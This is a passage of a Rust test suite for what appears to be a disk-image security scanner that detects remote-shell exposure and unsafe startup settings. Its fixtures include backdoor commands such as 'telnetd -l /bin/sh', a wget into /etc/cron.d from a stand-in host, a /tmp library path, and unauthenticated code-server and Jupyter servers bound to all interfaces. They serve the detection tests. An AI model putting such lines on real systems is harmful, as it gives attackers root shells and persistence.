        without.contains(&"/usr/libexec/login.sh".to_string()),
        "{without:?}"
    );
    little.file("/sbin/askfirst", 0o755, linked().bytes());
    let all = starts(&little);
    assert!(
        all.contains(&"/sbin/askfirst /usr/libexec/login.sh".to_string()),
        "{all:?}"
    );
    assert!(
        all.contains(&"exec /bin/ash --login".to_string()),
        "{all:?}"
    );
    // BusyBox asks by itself.
    little
        .file("/bin/busybox", 0o755, linked().bytes())
        .link("/sbin/init", "../bin/busybox");
    assert_eq!(starts(&little), without[2..]);

    // An address by DHCP needs a client, one that is written down does not.
    for (line, client) in [
        ("inet dhcp", true),
        ("inet6 dhcp", true),
        ("inet static", false),
    ] {
        let little = with_units(&["networking"]);
        little
            .file(
                &format!("{units}/networking.service"),
                0o644,
                "[Service]\nExecStart=/sbin/ifup -a\n",
            )
            .link(
                "/etc/systemd/system/multi-user.target.wants/networking.service",
                &format!("{units}/networking.service"),
            )
            .file("/sbin/ifup", 0o755, linked().bytes())
            .file("/sbin/dhcpcd", 0o755, linked().bytes())
            .file(
                "/etc/network/interfaces",
                0o644,
                format!("auto eth0\niface eth0 {line}\n"),
            );
        let started = starts(&little);
        let own = started.iter().any(|line| line.starts_with("dhcpcd eth0"));
        assert_eq!(own, client, "{line}: {started:?}");
    }
}

/// The same settings as those the server for logins is found by, with nothing
/// of the kind in them.
#[test]
fn a_name_in_the_settings_of_a_server_is_no_command() {
    for (path, text) in [
        ("/etc/ssh/sshd_config", "#ForceCommand telnetd\nForceCommand internal-sftp\nSubsystem telnetd /usr/bin/true\n"),
        ("/etc/pam.d/sshd", "auth required pam_unix.so telnetd\nsession optional pam_exec.so quiet /usr/bin/true telnetd\n"),
        ("/etc/aliases", "telnetd: root\nroot: telnetd, \"| /usr/bin/true\"\n"),
        ("/etc/rsyslog.conf", "if $programname == \"telnetd\" then /var/log/telnetd.log\n"),
        ("/etc/syslog-ng/syslog-ng.conf", "filter f_x { program(\"telnetd\"); };\n"),
        ("/etc/snmp/snmpd.conf", "extend telnetd /usr/bin/true\nproc telnetd 1\n"),
        ("/etc/dpkg/dpkg.cfg.d/x", "path-exclude=/usr/sbin/telnetd\n"),
        ("/etc/gdm3/PostLogin/Default.sample", "/usr/sbin/telnetd -l /bin/sh\n"),
    ] {
        let little = super::ways::systemd();
        little.file(path, 0o644, text);
        assert_eq!(says(&little, None, REMOTE), ["pass"], "{path}");
    }
}

/// Nobody can know every program and its settings. Where one that a rule looks
/// for stands in a command there, the answer says so.
#[test]
fn a_command_in_settings_nobody_is_known_to_read_is_said() {
    const COMMAND: &str = "start = /usr/sbin/telnetd -l /bin/sh\n";
    let said = |put: &dyn Fn(&Little)| {
        let little = super::ways::systemd();
        put(&little);
        assert_eq!(says(&little, None, REMOTE), ["pass"]);
        note(&little)
    };
    let one = said(&|l| {
        l.file("/etc/own/a.conf", 0o644, COMMAND);
    });
    assert!(
        one.contains("1 file names") && one.contains("`/etc/own/a.conf`"),
        "{one}"
    );
    let several = said(&|l| {
        l.file("/etc/own/a.conf", 0o644, COMMAND)
            .file(
                "/usr/local/etc/hooks/b",
                0o755,
                "#!/bin/sh\ntelnetd -l /bin/sh\n",
            )
            .file("/opt/own/c", 0o644, COMMAND);
    });
    assert!(several.contains("3 files name"), "{several}");
    for (path, text) in [
        (
            "/etc/own/a.conf",
            "# start = /usr/sbin/telnetd -l /bin/sh\n",
        ),
        ("/etc/own/a.conf", "telnet 23/tcp\ntelnetd = no\n"),
        ("/etc/services", "telnet\t\t23/tcp\n"),
        // Who reads these is known, and nothing is switched on by them.
        ("/etc/systemd/system/a.service", COMMAND),
        ("/etc/init.d/a", COMMAND),
        ("/etc/sv/a/run", COMMAND),
        // What a program may do.
        (
            "/etc/selinux/x/contexts/files/file_contexts",
            "/usr/sbin/telnetd -- x\n",
        ),
        ("/etc/apparmor.d/a", "/usr/sbin/telnetd mr,\n"),
        // Not on this disk.
        ("/etc/own/a.conf", "start = /usr/sbin/vsftpd -x\n"),
        // In another place there may be anything.
        ("/usr/share/doc/a", COMMAND),
        ("/srv/a", COMMAND),
    ] {
        let note = said(&|l| {
            l.file(path, 0o644, text);
        });
        assert!(!note.contains("like a command"), "{path}: {note}");
    }
}

/// systemd starts its unit where one asks for a service by name, and the script
/// of that name only where there is none. What a script is not told is empty.
#[test]
fn a_service_asked_for_by_name_is_its_unit() {
    let of = |unit: Option<&str>, asks: &str| {
        let little = starting(
            "/usr/local/sbin/start-it",
            format!("#!/bin/sh\n{asks}\n").as_bytes(),
        );
        little.tools().file(
            "/etc/init.d/y",
            0o755,
            "#!/bin/sh\ncase $1 in start) ;; *) exit;; esac\n[ -z \"$2\" ] && telnetd -l /bin/sh $2\n",
        );
        if let Some(unit) = unit {
            little.file("/usr/lib/systemd/system/y.service", 0o644, unit);
        }
        let rules = little.look(None);
        let rule = of(&rules, REMOTE);
        let found: Vec<String> = rule.findings.iter().map(|one| one.what.clone()).collect();
        assert!(
            !rule
                .findings
                .iter()
                .any(|one| one.why.contains("only where")),
            "{asks}"
        );
        found
    };
    let own = ["/etc/init.d/y: telnetd"];
    for asks in [
        "service y start",
        "invoke-rc.d --quiet y start",
        "/etc/init.d/y start",
    ] {
        assert_eq!(of(None, asks), own, "{asks}");
    }
    let unit = "[Service]\nExecStart=/bin/true\n";
    assert_eq!(of(Some(unit), "service y start"), [""; 0]);
    assert_eq!(of(Some(unit), "/etc/init.d/y start"), own);
    assert_eq!(of(None, "service y stop"), [""; 0]);
}

/// A file that starts something and is written with what nobody knows costs the
/// answer when that is done at the start, and is only said when it is done with
/// the packages.
#[test]
fn what_is_written_with_the_packages_is_only_said() {
    let line = "#!/bin/sh\nwget -O /etc/cron.d/x http://x\n";
    let system = |path: &str| {
        let little = ways::systemd();
        little.tools().file(path, 0o755, line);
        ways::enabled(&little, "ExecStart=/usr/local/sbin/go");
        little
    };
    let hook = "/etc/kernel/postinst.d/x";
    for (path, wanted) in [("/usr/local/sbin/go", "not_answered"), (hook, "pass")] {
        let little = system(path);
        let rules = little.look(None);
        assert_eq!(of(&rules, REMOTE).outcome.as_str(), wanted, "{path}");
        let limits = little.limits().join("\n");
        assert!(
            limits.contains(&format!("`{path}` writes `/etc/cron.d/x`")),
            "{limits}"
        );
    }
}

/// An editor and a notebook in a browser have a terminal in them: whoever gets
/// in has a shell.
#[test]
fn an_editor_and_a_notebook_in_a_browser_give_out_a_shell() {
    let system = |command: &str| {
        let little = good();
        for program in ["code-server", "jupyter", "jupyter-lab", "openvscode-server"] {
            little.file(&format!("/usr/bin/{program}"), 0o755, linked().bytes());
        }
        little.file(
            "/etc/init.d/rcS",
            0o755,
            format!("#!/bin/sh\n{command} &\n"),
        );
        little
    };
    for (command, is_open) in [
        ("code-server --auth none --bind-addr 0.0.0.0:8080", true),
        ("code-server --auth=none --bind-addr=[::]:8080", true),
        ("code-server --auth none --host 0.0.0.0 --port 80", true),
        // By itself it asks for a password, and hears only this machine.
        ("code-server --auth none", false),
        ("code-server --auth none --bind-addr 127.0.0.1:8080", false),
        ("code-server --auth none --bind-addr localhost:8080", false),
        (
            "code-server --auth none --socket /run/x --bind-addr 0.0.0.0:1",
            false,
        ),
        ("code-server --bind-addr 0.0.0.0:8080", true),
        (
            "code-server --bind-addr 0.0.0.0:443 --cert /etc/x.pem",
            false,
        ),
        (
            "code-server --bind-addr 0.0.0.0:443 --cert --auth none",
            true,
        ),
        ("jupyter lab --ip=0.0.0.0 --allow-root", true),
        ("jupyter notebook --ip '*'", true),
        (
            "jupyter-lab --ServerApp.ip=0.0.0.0 --ServerApp.token=",
            true,
        ),
        ("jupyter lab", false),
        ("jupyter lab --ip=localhost", false),
        (
            "jupyter server --ServerApp.ip=0.0.0.0 --ServerApp.certfile=/x.pem",
            false,
        ),
        (
            "jupyter lab --ip=0.0.0.0 --certfile=/x.pem --ServerApp.token=''",
            true,
        ),
        // That one serves nothing.
        ("jupyter nbconvert --ip=0.0.0.0", false),
        (
            "openvscode-server --host 0.0.0.0 --without-connection-token",
            true,
        ),
        ("openvscode-server --without-connection-token", false),
    ] {
        let found = with(&system(command), REMOTE);
        assert_eq!(found[0] != "pass", is_open, "{command}: {found:?}");
        let program = command.split(' ').next().unwrap();
        assert!(
            !is_open || found == [format!("/etc/init.d/rcS: {program}")],
            "{found:?}"
        );
    }
    // The same in the settings of root, who starts it.
    for (command, path, says, is_open) in [
        (
            "code-server",
            "/root/.config/code-server/config.yaml",
            "bind-addr: 0.0.0.0:8080\nauth: none\ncert: false\n",
            true,
        ),
        (
            "code-server --config /etc/code.yaml",
            "/etc/code.yaml",
            "bind-addr: 0.0.0.0:8080\nauth: password\ncert: true\n",
            false,
        ),
        (
            "code-server --bind-addr 127.0.0.1:80",
            "/root/.config/code-server/config.yaml",
            "bind-addr: 0.0.0.0:8080\nauth: none\n",
            false,
        ),
        (
            "jupyter lab",
            "/root/.jupyter/jupyter_server_config.py",
            "c = get_config()\nc.ServerApp.ip = '0.0.0.0'  # all\nc.ServerApp.token = \"\"\n",
            true,
        ),
        (
            "jupyter lab",
            "/etc/jupyter/jupyter_server_config.py",
            "# c.ServerApp.ip = '0.0.0.0'\n",
            false,
        ),
    ] {
        let little = system(command);
        little.file(path, 0o600, says);
        let found = with(&little, REMOTE);
        assert_eq!(found[0] != "pass", is_open, "{command}: {says}: {found:?}");
    }
}

/// The profile of everybody goes through a directory, in the ways in which
/// distributions write that.
#[test]
fn a_library_path_in_a_file_that_a_profile_reads_in_is_found() {
    const NEW: &str = "/etc/profile.d/zz-new.sh";
    for loops in [
        "for script in /etc/profile.d/*.sh ; do\n\tif [ -r \"$script\" ] ; then\n\t\t. \"$script\"\n\tfi\ndone\nunset script\n",
        "if [ -d /etc/profile.d ]; then\n for i in /etc/profile.d/*.sh; do\n  if [ -r $i ]; then\n   . $i\n  fi\n done\n unset i\nfi\n",
        "for i in /etc/profile.d/*.sh /etc/profile.d/sh.local ; do\n if [ -r \"$i\" ]; then\n  if [ \"${-#*i}\" != \"$-\" ]; then\n   . \"$i\"\n  else\n   . \"$i\" >/dev/null\n  fi\n fi\ndone\n",
        "[ -d /etc/profile.d ] && for FILE in /etc/profile.d/*.sh; do\n [ -e \"$FILE\" ] && . \"$FILE\"\ndone\nunset FILE\n",
        "for i in $(run-parts --list --regex '^[a-zA-Z0-9_][a-zA-Z0-9._-]*\\.sh$' /etc/profile.d); do\n if [ -r $i ]; then\n  . $i\n fi\ndone\nunset i\n",
        "for i in $(run-parts --list /etc/profile.d); do . $i; done\n",
    ] {
        let little = ways::systemd();
        little
            .file("/usr/bin/run-parts", 0o755, linked().bytes())
            .file("/etc/profile", 0o644, loops)
            .file("/etc/profile.d/a.sh", 0o644, "export A=b\n")
            .file(NEW, 0o644, "export LD_LIBRARY_PATH=/tmp/x:$LD_LIBRARY_PATH\n");
        let found = answers(&little, "library-paths-safe");
        let names = |one: &String| one.starts_with(NEW) && one.contains("/tmp/x");
        assert!(found.iter().any(names), "{loops}: {found:?}");
    }
}

/// What the firmware hands to the start is locked: the rules it can matter to
/// name the file and have no answer, and the others keep theirs.
#[test]
fn what_is_locked_and_for_the_start_is_named_where_it_can_matter() {
    const ALL: &[&str] = &[SETTINGS, FSTAB, MOUNTED, ROOT, EMPTY];
    const SETTINGS: &str = "kernel-runtime-settings";
    const FSTAB: &str = "fstab-points-at-this-disk";
    const MOUNTED: &str = "mounts-restricted";
    const ROOT: &str = "one-root-account";
    const EMPTY: &str = "no-empty-password";
    let little = || {
        let little = ways::systemd();
        little
            .file(
                "/boot/vmlinuz-6.12.1",
                0o644,
                crate::facts::kernel::make("6.12.1"),
            )
            .file(
                "/etc/fstab",
                0o644,
                "tmpfs /srv/x tmpfs nosuid,nodev,noexec 0 0\n",
            );
        little
    };
    let open = |little: &Little, path: &str| -> Vec<&str> {
        let rules = little.look(None);
        let open = ALL.iter().filter(|rule| {
            let rule = of(&rules, rule);
            let says = rule.note.as_deref().is_some_and(|note| note.contains(path));
            says && rule.outcome != Outcome::Pass
        });
        open.copied().collect()
    };
    for (name, wanted) in [
        ("sysctl.extra", &[SETTINGS][..]),
        ("fstab.extra", &[FSTAB, MOUNTED]),
        ("sysusers.extra", &[ROOT, EMPTY]),
        ("tmpfiles.extra", &[SETTINGS, ROOT, EMPTY]),
        ("userdb.user.ann", &[ROOT, EMPTY]),
        ("systemd.extra-unit.x.service", ALL),
        ("systemd.unit-dropin.cron.service", ALL),
        ("udev.rules.50-x", ALL),
        ("firstboot.locale", &[]),
        ("own", &[]),
    ] {
        for place in ["/boot/loader/credentials", "/efi/EFI/Linux/a.efi.extra.d"] {
            let path = format!("{place}/{name}.cred");
            let little = little();
            assert_eq!(open(&little, &path), [""; 0], "{path}");
            little.file(&path, 0o600, "x");
            assert_eq!(open(&little, &path), wanted, "{path}");
        }
    }
    // One that can be read is no secret: what it says counts.
    let little = little();
    ways::enabled(&little, "ExecStart=/bin/true\nImportCredential=sysctl.*");
    let redirects = "net.ipv4.conf.all.accept_redirects=1\n";
    little.file("/etc/credstore/sysctl.extra", 0o600, redirects);
    assert_eq!(open(&little, "/etc/credstore/sysctl.extra"), [""; 0]);
    let found = answers(&little, SETTINGS);
    assert!(
        found
            .iter()
            .any(|one| one.contains("/etc/credstore/sysctl.extra")),
        "{found:?}"
    );
}

/// A service that a script switches on only where something is so hangs on that,
/// with all that it starts: the words that say so are those next to it. This is
/// the form in which Raspberry Pi OS switches SSH on. Where something else asks
/// for it at every start, it hangs on nothing.
#[test]
fn a_service_that_a_script_starts_in_a_branch_hangs_on_that() {
    const SERVICE: &str = "/usr/lib/systemd/system/own.service: /usr/sbin/own -k";
    const SCRIPT: &str = "/usr/local/sbin/step: true";
    let started = |switches: &str, more: &str| -> Vec<String> {
        let little = ways::systemd();
        little.tools();
        ways::enabled(&little, "Type=oneshot\nExecStart=/usr/local/sbin/go");
        let script = format!(
            "#!/bin/sh\nif ! WHERE=$(/usr/bin/where); then\n  exit 1\nfi\nFOUND=0\n\
             for file in \"$WHERE/ssh\" \"$WHERE/ssh.txt\"; do\n  [ -e \"$file\" ] || continue\n  \
             FOUND=1\ndone\nif [ \"$FOUND\" = \"1\" ]; then\n  {switches}\nfi\n"
        );
        little
            .file("/usr/local/sbin/go", 0o755, script)
            .file("/usr/local/sbin/step", 0o755, "#!/bin/sh\ntrue x\n")
            .file("/usr/bin/where", 0o755, linked().bytes())
            .file("/usr/sbin/own", 0o755, linked().bytes())
            .file(
                "/usr/lib/systemd/system/own.service",
                0o644,
                format!("[Unit]\n{more}\n[Service]\nExecStartPre=/usr/local/sbin/step\nExecStart=/usr/sbin/own -k\n"),
            );
        let all = crate::what_starts(little.path("/").as_path()).into_iter();
        all.filter(|line| line.starts_with(SERVICE) || line.starts_with(SCRIPT))
            .collect()
    };
    let hangs = "(only where `[ \"$FOUND\" = \"1\" ]` succeeds)";
    for switches in [
        "systemctl enable --now --no-block own",
        "systemctl start own.service",
        "systemctl restart own",
        "service own start",
    ] {
        let found = started(switches, "");
        assert_eq!(found.len(), 2, "{switches}: {found:?}");
        assert!(
            found.iter().all(|line| line.ends_with(hangs)),
            "{switches}: {found:?}"
        );
    }
    // What the service needs hangs on the same, and something else starts it.
    let little = |wanted: bool| {
        let little = ways::systemd();
        little.tools();
        ways::enabled(&little, "Type=oneshot\nExecStart=/usr/local/sbin/go");
        little
            .file(
                "/usr/local/sbin/go",
                0o755,
                "#!/bin/sh\n[ -e /run/x ] && systemctl start a\n",
            )
            .file(
                "/usr/lib/systemd/system/a.service",
                0o644,
                "[Unit]\nWants=own.service\n[Service]\nExecStart=/bin/true\n",
            )
            .file(
                "/usr/lib/systemd/system/own.service",
                0o644,
                "[Service]\nExecStart=/usr/sbin/own -k\n",
            )
            .file(
                "/usr/local/sbin/late",
                0o755,
                "#!/bin/sh\nsystemctl start own\n",
            )
            .file("/usr/sbin/own", 0o755, linked().bytes());
        if wanted {
            little.file(
                "/etc/cron.d/late",
                0o644,
                "@reboot root /usr/local/sbin/late\n",
            );
        }
        let all = crate::what_starts(little.path("/").as_path()).into_iter();
        all.filter(|line| line.starts_with(SERVICE))
            .collect::<Vec<_>>()
    };
    assert_eq!(
        little(false),
        [format!("{SERVICE} (only where `[ -e /run/x ]` succeeds)")]
    );
    assert!(
        little(true).contains(&SERVICE.to_string()),
        "{:?}",
        little(true)
    );
}

/// `run-parts` starts what may be started, and leaves out all else.
#[test]
fn of_a_directory_only_what_may_be_started_is() {
    let little = starting(
        "/usr/local/sbin/go",
        b"#!/bin/sh\ncd /usr/share\nrun-parts own\n",
    );
    for (mode, wanted) in [(0o644, "pass"), (0o755, "fail")] {
        little.file("/usr/share/own/x", mode, "#!/bin/sh\ntelnetd -l /bin/sh\n");
        let found = answers(&little, REMOTE);
        assert_eq!(found.last().unwrap(), wanted, "{mode:o}: {found:?}");
    }
}

/// With `--list` it only says which there are, by a pattern if it is given one,
/// and a shell reads them: they need not be ones that may be started.
#[test]
fn of_what_is_listed_for_a_shell_only_the_names_count() {
    for (says, wanted) in [
        ("--list /usr/share/own", "fail"),
        ("--list --regex '^[a-z]*\\.sh$' /usr/share/own", "fail"),
        ("--regex='\\.sh$' --list /usr/share/own", "fail"),
        ("--list --regex '\\.csh$' /usr/share/own", "pass"),
    ] {
        let script = format!("#!/bin/sh\nfor x in $(run-parts {says}); do . $x; done\n");
        let little = starting("/usr/local/sbin/go", script.as_bytes());
        little.file("/usr/share/own/x.sh", 0o644, "telnetd -l /bin/sh\n");
        let found = answers(&little, REMOTE);
        assert_eq!(found.last().unwrap(), wanted, "{says}: {found:?}");
    }
}

/// A user, or whoever writes into the journal, can have the name of a program:
/// what is started stands behind that.
#[test]
fn the_name_of_a_user_is_not_the_program() {
    for line in [
        "runuser -u git -- /usr/local/sbin/go",
        "runuser -u git /usr/local/sbin/go x",
        "sudo -n -u git -g git /usr/local/sbin/go",
        "su git /usr/local/sbin/go",
        "exec -a git /usr/local/sbin/go",
        "gosu git /usr/local/sbin/go",
        "s6-setuidgid git nice -n 5 /usr/local/sbin/go",
        "chpst -b git -u git /usr/local/sbin/go",
        "systemd-cat -t git -p err /usr/local/sbin/go",
        "systemd-run --unit git /usr/local/sbin/go",
        "start-stop-daemon --start --name git --chuid git --exec /usr/local/sbin/go",
        "start-stop-daemon -S -n git -c git -x /usr/local/sbin/go",
        // These have no name behind that letter.
        "nsenter -t 1 -m -u /usr/local/sbin/go",
        "unshare -u /usr/local/sbin/go",
    ] {
        let little = starting(
            "/usr/local/sbin/start-it",
            format!("#!/bin/sh\n{line}\n").as_bytes(),
        );
        little
            .file(
                "/usr/local/sbin/go",
                0o755,
                "#!/bin/sh\ntelnetd -l /bin/sh\n",
            )
            .file("/usr/bin/git", 0o755, linked().bytes());
        let found = answers(&little, REMOTE);
        assert!(
            found[0].starts_with("/usr/local/sbin/go: telnetd"),
            "{line}: {found:?}"
        );
    }
}

/// procd puts a service with a jail behind a program of its own, where that is
/// on the disk: this one runs then, too, and with the rights of root.
#[test]
fn an_instance_of_procd_with_a_jail_is_started_by_way_of_ujail() {
    let started = |jail: &str, has_ujail: bool| -> Vec<String> {
        let little = ways::with_first("procd");
        little
            .file(
                "/etc/init.d/x",
                0o755,
                format!(
                    "#!/bin/sh /etc/rc.common\nSTART=50\nstart_service() {{\n\
                     \tprocd_open_instance\n\tprocd_set_param command /usr/sbin/own -k\n\
                     \t{jail}\n\tprocd_set_param respawn\n\tprocd_close_instance\n}}\n"
                ),
            )
            .link("/etc/rc.d/S50x", "../init.d/x")
            .file("/usr/sbin/own", 0o755, linked().bytes());
        if has_ujail {
            little.file("/sbin/ujail", 0o755, linked().bytes());
        }
        let all = crate::what_starts(little.path("/").as_path()).into_iter();
        all.filter(|line| line.contains("/sbin/ujail")).collect()
    };
    let jail = "procd_add_jail own ubus log";
    let line = "/etc/init.d/x: /sbin/ujail -n own -- /usr/sbin/own -k";
    assert_eq!(started(jail, true), [line]);
    let asks = |file: &str| format!("[ -x /sbin/ujail -a -e {file} ] && {jail}");
    assert_eq!(started(&asks("/etc/rc.d/S50x"), true), [line]);
    assert!(started(&asks("/etc/capabilities/own.json"), true).is_empty());
    let found = started(&asks("/run/own.json"), true);
    let is_one = |one: &String| one.starts_with(line) && one.contains("only where");
    assert!(found.iter().any(is_one), "{found:?}");
    assert_eq!(started(jail, false), [""; 0]);
    assert!(started("true", true).is_empty());
}

/// Which program a script of OpenRC names can hang on branches: each of them is
/// one that may be started, also the one where no branch is taken. This is the
/// form of Alpine's script for the SSH server.
#[test]
fn every_program_that_a_script_of_openrc_may_name_is_told() {
    let little = ways::with_first("openrc-init");
    little
        .file(
            "/etc/init.d/x",
            0o755,
            "#!/sbin/openrc-run\ncommand=\"${OWN:-\"/usr/sbin/plain\"}\"\ncommand_args=\"-f x\"\n\
             asks() {\n\t\"$command\" -G 2>/dev/null | grep -iqxE -e \"$1\"\n}\n\
             if [ -x /run/own/one ] && command=\"/run/own/one\" \\\n\
             \t\tasks \"(A|B)c yes\"; then\n\tcommand=\"${OWN:-\"/run/own/one\"}\"\n\
             elif [ -x /run/own/two ] && command=/run/own/two asks \"D yes\"; then\n\
             \tcommand=/run/own/two\nfi\n",
        )
        .link("/etc/runlevels/default/x", "/etc/init.d/x")
        .file("/usr/sbin/plain", 0o755, linked().bytes());
    let all = crate::what_starts(little.path("/").as_path());
    for program in ["/usr/sbin/plain", "/run/own/one", "/run/own/two"] {
        let line = format!("/etc/init.d/x: {program} -f x");
        assert!(
            all.iter().any(|one| one.starts_with(&line)),
            "{line}: {all:#?}"
        );
    }
    // Files that are nowhere, and that nobody makes, are in no branch.
    let bytes = std::fs::read_to_string(little.path("/etc/init.d/x")).unwrap();
    little.file(
        "/etc/init.d/x",
        0o755,
        bytes.replace("/run/own/", "/usr/own/"),
    );
    let all = crate::what_starts(little.path("/").as_path());
    let own: Vec<&String> = all.iter().filter(|one| one.contains(" -f x")).collect();
    assert_eq!(own, ["/etc/init.d/x: /usr/sbin/plain -f x"]);
}

/// Alpine's script for the SSH server starts it each time, and tells it more
/// where a name is another; what it does when it is told to `reload` comes too
/// late to say anything of that.
#[test]
fn a_service_of_openrc_that_is_not_told_the_same_each_time_is_started_each_time() {
    let little = ways::with_first("openrc-init");
    little
        .file("/usr/sbin/sshd", 0o755, server("9.9p1"))
        .file("/etc/ssh/sshd_config", 0o600, "StrictModes no\n")
        .file(
            "/etc/init.d/sshd",
            0o755,
            "#!/sbin/openrc-run\ncommand=/usr/sbin/sshd\npidfile=\"${OWN:-/run/a.pid}\"\n\
             checkconfig() {\n\t[ \"$pidfile\" != /run/a.pid ] \\\n\t\t&& \
             command_args=\"$command_args -o PidFile=$pidfile\"\n\
             \t\"$command\" -t $command_args || return 1\n}\nstart_pre() {\n\tcheckconfig\n}\n\
             reload() {\n\tcheckconfig\n}\n",
        )
        .link("/etc/runlevels/default/sshd", "/etc/init.d/sshd");
    let rules = little.look(None);
    let rule = of(&rules, "ssh-server-settings");
    let one = rule.findings.iter().find(|one| one.what == "StrictModes");
    let why = &one.unwrap().why;
    assert!(why.ends_with(").") && !why.contains("only"), "{why}");
    let all = crate::what_starts(little.path("/").as_path());
    let starts = |line: &&String| {
        let its = line.strip_prefix("/etc/init.d/sshd: /usr/sbin/sshd");
        its.is_some_and(|words| !words.starts_with(" -t"))
    };
    let own: Vec<&str> = all.iter().filter(starts).map(String::as_str).collect();
    let lines = [
        "/etc/init.d/sshd: /usr/sbin/sshd",
        "/etc/init.d/sshd: /usr/sbin/sshd $command_args -o PidFile=/run/a.pid",
    ];
    assert!(
        own.len() == 2 && lines.iter().all(|line| own.contains(line)),
        "{own:#?}"
    );
}

/// A script is read with the word that the start gives it, however long it is
/// and whatever else it is told at other times: what it does for a word that it
/// never gets is not done.
#[test]
fn a_long_script_does_what_the_start_tells_it() {
    let script = |start: &str| {
        let long = "# There is more to say of this than there is room for here.\n".repeat(6000);
        let writes = "echo \"* * * * * root $(cat /run/x)\" > /etc/cron.d/x";
        format!(
            "#!/bin/sh\n{long}main() {{\n case \"$1\" in\n start) {start} ;;\n reload) sync ;;\n \
             stop) sync ;;\n set-up) {writes} ;;\n esac\n}}\n( main \"$@\" )\n"
        )
    };
    let little = |start: &str| {
        let little = ways::systemd();
        let go = "/usr/local/sbin/go";
        ways::enabled(
            &little,
            &format!("ExecStart={go} start\nExecReload={go} reload\nExecStop={go} stop"),
        );
        little.file(go, 0o755, script(start)).file(
            "/usr/lib/udev/rules.d/x.rules",
            0o644,
            format!("RUN+=\"{go} reload\"\n"),
        );
        little
    };
    let one = little("true");
    assert_eq!(answers(&one, REMOTE), ["pass"], "{:#?}", one.limits());
    // It does it at the start, or for a word that only the running system knows.
    for start in ["go set-up", "main set-up", "main \"$(cat /run/x)\""] {
        assert_eq!(answers(&little(start), REMOTE), ["not_answered"], "{start}");
    }
}

fn answers(little: &Little, rule: &str) -> Vec<String> {
    let rules = little.look(None);
    let rule = of(&rules, rule);
    let found = rule
        .findings
        .iter()
        .map(|one| format!("{}: {}", one.what, one.why));
    found.chain([rule.outcome.as_str().to_string()]).collect()
}

/// A script that writes units may ask for a word on the kernel's line that keeps
/// it from doing so: without the word it does. Another one waits for its word.
/// Which words the kernel is told stands in the boot loader's files, so what a
/// script asks about them has an answer.
#[test]
fn what_a_generator_asks_of_the_kernels_words_has_an_answer() {
    let is_started = |body: &str, words: &str| {
        let little = with_systemd();
        little.tools();
        little
            .file(
                "/boot/loader/entries/a.conf",
                0o644,
                format!("title A\nlinux /vmlinuz\noptions root=LABEL=x {words}\n"),
            )
            .file(
                "/usr/lib/systemd/system-generators/own",
                0o755,
                format!("#!/bin/sh\n{body}\n"),
            )
            .file("/usr/lib/systemd/system/own.target", 0o644, "[Unit]\n")
            .file(
                "/usr/lib/systemd/system/own.service",
                0o644,
                "[Service]\nExecStart=/usr/sbin/telnetd -F -l /bin/sh\n",
            )
            .link(
                "/etc/systemd/system/own.target.wants/own.service",
                "/usr/lib/systemd/system/own.service",
            )
            .link("/usr/sbin/telnetd", "/bin/busybox");
        let startup = crate::facts::startup::Startup::read(&little.tree);
        startup.units.found.contains_key(&b"own.service"[..])
    };
    const LINK: &str =
        "ln -snf /usr/lib/systemd/system/own.target \"$2/multi-user.target.wants/own.target\"";
    let ways = |asks: &str| -> Vec<String> {
        [
            "grep -q own=yes /proc/cmdline && LINK",
            "grep -q own=yes < /proc/cmdline && LINK",
            "cat /proc/cmdline | grep -q own=yes && LINK",
            "grep -qE '(^| )own=yes( |$)' /proc/cmdline && LINK",
            "[ -n \"$(grep own=yes /proc/cmdline)\" ] && LINK",
            "read line < /proc/cmdline\ncase \" $line \" in *\" own=yes \"*) LINK;; esac",
            "line=$(cat /proc/cmdline)\ncase \" $line \" in *\" own=yes \"*) LINK;; esac",
            "line=$(< /proc/cmdline)\ncase \" $line \" in *\" own=yes \"*) LINK;; esac",
            "[ -r /proc/cmdline ] && read line < /proc/cmdline\ncase \"$line\" in *own=yes*) LINK;; esac",
            "for word in $(cat /proc/cmdline); do case $word in own=yes) LINK;; esac; done",
            "for word in $(cat /proc/cmdline); do [ \"$word\" = own=yes ] && go=1; done\n\
             [ -n \"$go\" ] && LINK",
            "go=no\nread line < /proc/cmdline\nfor word in $line; do case $word in own=yes) go=yes;; \
             esac; done\nif [ $go = yes ]; then LINK; fi",
            "read -r line < /proc/cmdline\n[ \"${line#*own=yes}\" != \"$line\" ] && LINK",
            "grep -q own=yes /proc/cmdline || exit 0\nLINK",
            "read line < /proc/cmdline\ncase \"$line\" in *own=yes*) ;; *) exit 0;; esac\nLINK",
            "want() { read line < /proc/cmdline; case \"$line\" in *own=yes*) return 0;; esac; \
             return 1; }\nif want; then LINK; fi",
            // Nobody follows these: what waits for a word does nothing without it.
            "sed 's/ /\\n/g' /proc/cmdline | grep -qx own=yes && LINK",
            "awk '/own=yes/ { found = 1 } END { exit !found }' /proc/cmdline && LINK",
            "while read line; do case \"$line\" in *own=yes*) LINK;; esac; done < /proc/cmdline",
        ]
        .map(|way| way.replace("LINK", asks))
        .to_vec()
    };
    for way in ways(LINK) {
        assert!(!is_started(&way, "quiet"), "{way}");
        assert!(is_started(&way, "own=yes quiet"), "{way}");
    }
    for way in [
        "grep -q own=no /proc/cmdline && exit 0\nLINK",
        "if ! grep -q own=no /proc/cmdline; then LINK; fi",
        "if grep -q own=no /proc/cmdline; then :; else LINK; fi",
        "for word in $(cat /proc/cmdline); do [ \"$word\" = own=no ] && exit 0; done\nLINK",
        "read line < /proc/cmdline\ncase \" $line \" in *\" own=no \"*) exit 0;; esac\nLINK",
        "read line < /proc/cmdline\ncase \" $line \" in *\" own=no \"*) ;; *) LINK;; esac",
        "go=yes\nread line < /proc/cmdline\nfor word in $line; do case $word in own=no) go=no;; esac; \
         done\nif [ $go = yes ]; then LINK; fi",
        "stop() { read line < /proc/cmdline; case \"$line\" in *own=no*) return 0;; esac; return 1; \
         }\nif stop; then exit 0; fi\nLINK",
        // cloud-init's, as it was up to its release 23: whether it does goes by
        // more than the word.
        "result=on\nread line < /proc/cmdline\nword=${line##* own=}\n[ \"$word\" = no ] && \
         result=off\nif [ $result = on ]; then\n [ -e \"$2/x\" ] || LINK\nfi",
    ] {
        let way = way.replace("LINK", LINK);
        assert!(is_started(&way, "quiet"), "{way}");
    }
}

/// A function that says yes in one place and no at its end says one of both, and
/// not what stands last.
#[test]
fn a_function_that_returns_in_two_places_says_one_of_both() {
    let started = |body: &str| {
        let little = with_systemd();
        little.tools();
        little
            .file(
                "/usr/lib/systemd/system/own.service",
                0o644,
                "[Service]\nExecStart=/usr/bin/own\n",
            )
            .link(
                "/etc/systemd/system/multi-user.target.wants/own.service",
                "/usr/lib/systemd/system/own.service",
            )
